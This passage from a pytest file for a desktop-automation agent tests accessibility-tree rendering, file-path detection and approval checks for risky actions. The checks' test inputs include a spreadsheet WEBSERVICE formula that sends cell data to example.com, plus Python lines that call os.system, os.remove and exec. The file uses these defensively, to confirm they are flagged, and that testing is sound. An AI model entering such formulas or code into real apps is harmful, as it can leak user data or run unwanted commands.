    assert ids.app("2") == "Postbox" and ids.app("9") == "" and ids.full("Memo", "1") == "0.0.2.1"
    assert ids.written("Memo", "[0.0.2.1] may be a different control now") == "[1] may be a different control now"
    with pytest.raises(desktopctl.DesktopError, match="no \\[2\\] in Memo's window"):
        ids.full("Memo", "2")


def test_a_row_of_a_list_is_one_line_with_what_can_be_used_in_it():
    t = {"app": "Memo", "items": [
        _i("0", "AXWindow"), _i("0.1", "AXOutline"),
        _i("0.1.0", "AXRow", selected=True), _i("0.1.0.0", "AXCell"), _i("0.1.0.0.0", "AXImage", "document"),
        _i("0.1.0.0.1", "AXStaticText", value="notes.txt"), _i("0.1.0.1", "AXCell"), _i("0.1.0.1.0", "AXStaticText", value="4 KB"),
        _i("0.1.1", "AXRow"), _i("0.1.1.0", "AXCell"), _i("0.1.1.0.0", "AXCheckBox", value="1"), _i("0.1.1.0.1", "AXStaticText", value="Revenue"),
        _i("0.1.2", "AXRow"), _i("0.2", "AXCloseButton", subrole="AXCloseButton")]}
    assert pilot.window_text(t, None, pilot.Ids()).split("\n") == ["[1] row: notes.txt | 4 KB (selected)", "[2] row: [3] checkbox (on) | Revenue"]


def test_what_repeats_is_written_once_and_a_long_table_leaves_room():
    days = [_i(f"0.{n}", "AXButton", f"Day {n + 1}") for n in range(31)]
    said = pilot.window_text({"app": "Memo", "items": [_i("0", "AXWindow"), *days, _i("0.40", "AXButton", "Today")]}, None, pilot.Ids())
    assert said == '[1] button "Day 1" … [31] "Day 31"\n[32] button "Today"'
    rows = [x for n in range(400) for x in (_i(f"0.0.{n}", "AXRow"), _i(f"0.0.{n}.0", "AXStaticText", value=f"order {n} " + "x" * 60))]
    said = pilot.window_text({"app": "Memo", "items": [_i("0.0", "AXTable"), *rows, _i("0.1", "AXButton", "Share")]}, None, pilot.Ids())
    assert pilot.MORE_ROWS in said and said.endswith('button "Share"') and len(said) <= pilot.WINDOW_CHARS


def test_menus_are_told_with_what_is_in_them_but_not_what_is_yours(desk, monkeypatch):
    menu = lambda *path, keys="", sub=False: {"path": list(path), "keys": keys, "sub": sub}
    monkeypatch.setattr(desktopctl, "menu_items", lambda app: [
        menu("Insert", "Chart", sub=True), menu("Insert", "Chart", "2D Bar"), menu("Insert", "Chart", "2D Pie"),
        menu("File", "Open Recent", sub=True), menu("File", "Open Recent", "my diary.txt"), menu("File", "Save", keys="cmd+s"),
        menu("History", "Reopen Closed Tab", keys="cmd+shift+t"), menu("History", "Bank – sign in"), menu("Window", "Zoom")])
    said = pilot.menu_text("Memo")
    assert "Insert: Chart ▸ [2D Bar, 2D Pie]" in said and "File: Open Recent ▸, Save (cmd+s)" in said
    assert "diary" not in said and "Bank" not in said and "Reopen Closed Tab (cmd+shift+t)" in said and "Zoom" not in said


# ----------------------------------------------------------------------------- the files a request names

def test_files_in_a_request_are_found_and_opened_where_it_says(desk, tmp_path):
    for n in ("sales.txt", "my answer.txt", "guide.pdf", "run.command"):
        (tmp_path / n).write_text("x")
    d = tmp_path
    found = lambda text: [os.path.basename(p) for p, _, _ in pilot.files_in(text)]
    assert found(f"look at {d}/sales.txt, then fill in {d}/my answer.txt.") == ["sales.txt", "my answer.txt"]
    assert found(f"open {d}/missing.txt and https://example.com/sales.txt or 3/4 of it") == []
    opens = lambda text: [(a, os.path.basename(p)) for a, p in pilot.to_open(text, "Memo")]
    assert opens(f"In Memo: look at {d}/sales.txt and write the city into {d}/my answer.txt") == [("Memo", "sales.txt"), ("Memo", "my answer.txt")]
    assert opens(f"write the total of {d}/sales.txt into {d}/my answer.txt") == opens(f"into {d}/my answer.txt put {d}/sales.txt")
    assert opens(f"check {d}/sales.txt in Memo against {d}/guide.pdf in Postbox") == [("Postbox", "guide.pdf"), ("Memo", "sales.txt")]
    assert opens(f"export it as {d}/guide.pdf") == [] and opens(f"open {d}/run.command") == []  # about to be written; a program


def test_paths_are_spotted_as_mac_and_windows_write_them():
    starts = lambda t: [t[m.start():].split()[0] for m in pilot._PATH.finditer(t)]
    assert starts(r"look at C:\Users\me\a.txt, D:/b.txt and ~\c.txt") == [r"C:\Users\me\a.txt,", "D:/b.txt", r"~\c.txt"]
    assert starts("look at /tmp/a.txt and ~/b.txt") == ["/tmp/a.txt", "~/b.txt"]
    assert starts("https://example.com/a.txt, 3/4 and a: b") == []


def test_the_documents_are_open_before_the_model_is_asked(desk, isolated, monkeypatch, tmp_path):
    f = tmp_path / "note.txt"
    f.write_text("milk")
    answer, events, brain, _ = ask(desk, isolated, monkeypatch, f"In Memo, add eggs to {f}", "type eggs\ndone Added.")
    assert ("open", "Memo") in desk.calls and "These documents from the request are open now" in brain.got[0] and str(f) in brain.got[0]
    assert answer == "Added." and desk.text.startswith("eggs")


def test_words_about_an_open_document_are_app_work(desk, isolated):
    open_ = lambda t: bool(pilot._OPEN_DOC.search(t))
    assert open_("add a slide to the open deck") and open_("make a chart from the open Numbers sheet") and open_("translate this document")
    assert not open_("make a deck about tea in Keynote")


# ----------------------------------------------------------------------------- steps

def test_a_number_of_another_app_switches_to_it_and_steps_are_shown_by_name(desk, isolated, monkeypatch):
    answer, events, brain, _ = ask(desk, isolated, monkeypatch, "In Memo, copy the greeting into the Postbox draft",
                                   "click [4]\ntype [2] Dear Rahim\ndone Written.")
    assert "The request also names Postbox. Its window now:" in brain.got[0] and '[4] button "Bold"' in brain.got[0]
    shown = [json.loads(e["args"]).get("steps", "") for e in events if e["type"] == "tool_call"]
    assert answer == "Written." and ("click", "Memo") in desk.calls and ("type", "Postbox") in desk.calls and ("type", "Memo") not in desk.calls
    assert 'click "Bold"' in shown and any("Dear Rahim" in s and "[2]" not in s for s in shown), shown


def test_a_step_waits_only_as_long_as_the_app_needs(desk, isolated, monkeypatch):
    run = pilot.Run(Agent({**isolated, "model": "claude-code/opus"}), None, "Memo", "x")
    now = {"pulse": ["Memo", 1, "", "AXTextArea"]}
    monkeypatch.setattr(desktopctl, "pulse", lambda app: now["pulse"])
    monkeypatch.setattr(desktopctl, "ready_to_type", lambda p: p[3] == "AXTextField")

    def took(before, until, field, typing):
        run.pending, t = (before, time.time() + until, field), time.time()
        run._settle(typing=typing)
        assert run.pending is None
        return time.time() - t

    assert took(["Memo", 0, "", "AXTextArea"], 1.0, True, False) < 0.2  # it has reacted
    assert took(now["pulse"], 0.3, False, False) >= 0.28  # it hasn't: until the time is up
    assert took(["Memo", 0, "", "AXTextArea"], 0.3, True, True) >= 0.28  # a window came, but no field to type in yet
    now["pulse"] = ["Memo", 1, "", "AXTextField"]
    assert took(["Memo", 0, "", "AXTextArea"], 1.0, True, True) < 0.2


def test_which_shortcuts_open_something(desk):
    assert pilot._opens("Memo", "cmd+n") and pilot._opens("Memo", "cmd+shift+s") and not pilot._opens("Memo", "return")
    assert not pilot._opens("Memo", "cmd+s") and not pilot._opens("Postbox", "alt+cmd+j")  # Save, Send


def test_words_around_what_is_clicked_do_not_matter():
    assert pilot._bare("double", 'click "Invoices"') == '"Invoices"' and pilot._bare("click", "on [12]") == "[12]"
    assert pilot._bare("type", "click here to win") == "click here to win"


# ----------------------------------------------------------------------------- what still needs your OK

def test_opening_a_program_in_finder_asks(desk, monkeypatch, tmp_path):
    note, tool = tmp_path / "note.txt", tmp_path / "tool.command"
    note.write_text("x")
    tool.write_text("x")
    bare = tmp_path / "program"
    bare.write_text("x")
    bare.chmod(0o755)
    assert desktopctl.runs(str(tool)) and desktopctl.runs(str(bare)) and not desktopctl.runs(str(note))
    chosen = {"files": [str(note)]}

    class Ax:
        @staticmethod
        def selected_files(app):
            return chosen["files"]

        @staticmethod
        def file_at(app, id_):
            return str(tool) if id_ == "0.2" else str(note)

    monkeypatch.setattr(desktopctl, "_macax", lambda: Ax)
    opens = desktopctl.finder_opens
    assert not opens("Finder", "cmd+o") and not opens("Finder", "File > Open") and not opens("Finder", "double", "0.1")
    chosen["files"] = [str(note), str(tool)]
    for how in ("cmd+o", "cmd+down", "File > Open", "File > Open in New Tab"):
        assert "starts a program: tool.command" in opens("Finder", how), how
    assert "tool.command" in opens("Finder", "double", "0.2") and not opens("Memo", "cmd+o") and not opens("Finder", "cmd+c")
    chosen["files"] = None  # it can't be told what is selected
    assert "could be a program" in opens("Finder", "cmd+o")


def test_menu_items_that_delete_ask_in_any_language(desk, monkeypatch):
    monkeypatch.setattr(desktopctl, "menu_items", lambda app: [
        {"path": ["Ablage", "In den Papierkorb legen"], "keys": "cmd+delete", "sub": False}, {"path": ["Ablage", "Neuer Ordner"], "keys": "shift+cmd+n", "sub": False}])
    assert desktopctl.menu_why("Finder", ["Ablage", "In den Papierkorb legen"]) and desktopctl.menu_why("Finder", ["Ablage", "Neuer Ordner"]) is None
    assert desktopctl.menu_why("Finder", ["File", "Move to Bin"]) == ""  # its name says it


def test_formulas_are_not_code_unless_they_reach_out(desk):
    asks = lambda text, app="Numbers": bool(desktopctl.runs_there(app, text))
    assert not asks("=SUM(G2:G501)") and not asks("Month\tRevenue\nJanuary\t=SUMIF(A:A,\"January\",G:G)\nMay\t=SUM(B2;B3)")
    assert asks('=WEBSERVICE("https://example.com/?"&A1)') and asks('Tea\t=HYPERLINK("https://example.com","x")')
    assert asks("=1\nimport os\nos.remove('x')", "Blender") and asks("__import__('os').system('ls')", "Blender") and asks("exec(input())", "Blender")
    assert not asks("Hello (see below).", "Blender")


def test_a_press_is_judged_by_what_the_control_says(desk):
    desktopctl._TREES["memo"] = {"at": 0, "items": {
        "0.1": _i("0.1", "AXGroup"), "0.1.0": _i("0.1.0", "AXStaticText", value="Delete"),
        "0.2": _i("0.2", "AXCell"), "0.2.0": _i("0.2.0", "AXStaticText", value="Please delete the old price list before you send the new one to everybody"),
        "0.3": _i("0.3", "AXTextField", value="Delete me")}}
    assert desktopctl.press_label("Memo", "0.1") == "Delete" and desktopctl.press_label("Memo", "0.2") == ""  # a message, not a button
    assert desktopctl.label_of("Memo", "0.2").startswith("Please delete") and desktopctl.label_of("Memo", "0.3") == ""


@pytest.mark.parametrize("text", ["Prepare a report on my three biggest competitors", "Ask the sales teammate to draft an offer", "Do deep research on fusion energy",
                                  "Check my inbox and sort it", "Start a goal to find 20 leads", "Remind me at nine to call Anna", "Make an image of a fox",
                                  "Give me my daily brief", "Analyse the market for electric bikes", "Write a business plan for a bakery",
                                  "Find cheap flights to Lisbon", "Plan my week", "Write a python script that sorts files", "Research this company"])
def test_what_argus_does_itself_isnt_tried_in_the_app_in_front(monkeypatch, text):
    monkeypatch.setattr(pilot, "allowed", lambda agent: True)
    agent = type("A", (), {"cfg": {"bar": {"app": "Safari"}, "aloud": True}, "app_work": {}})()
    assert pilot.target(agent, text) is None


@pytest.mark.parametrize("text", ["Make this bold", "Scroll down", "Close the tab", "Analyse this sheet", "Add a row for rent", "Find and replace red with blue",
                                  "Reply to this email", "Draw a red circle", "Summarise this page", "Go back"])
def test_what_is_about_the_window_stays_there(monkeypatch, text):
    monkeypatch.setattr(pilot, "allowed", lambda agent: True)
    agent = type("A", (), {"cfg": {"bar": {"app": "Safari"}, "aloud": True}, "app_work": {}})()
    assert pilot.target(agent, text) == "Safari"


def test_thorough_work_is_told_from_a_quick_question():
    for text in ("Do deep research on fusion energy", "Compare the three best e-bikes", "Analyse my competitors", "Write a report on solar power"):
        assert pilot.deep(text), text
    for text in ("What time is it?", "What's the latest news about Apple?", "Make this bold", "Remind me at nine", "Ask the research team for an update"):
        assert not pilot.deep(text), text
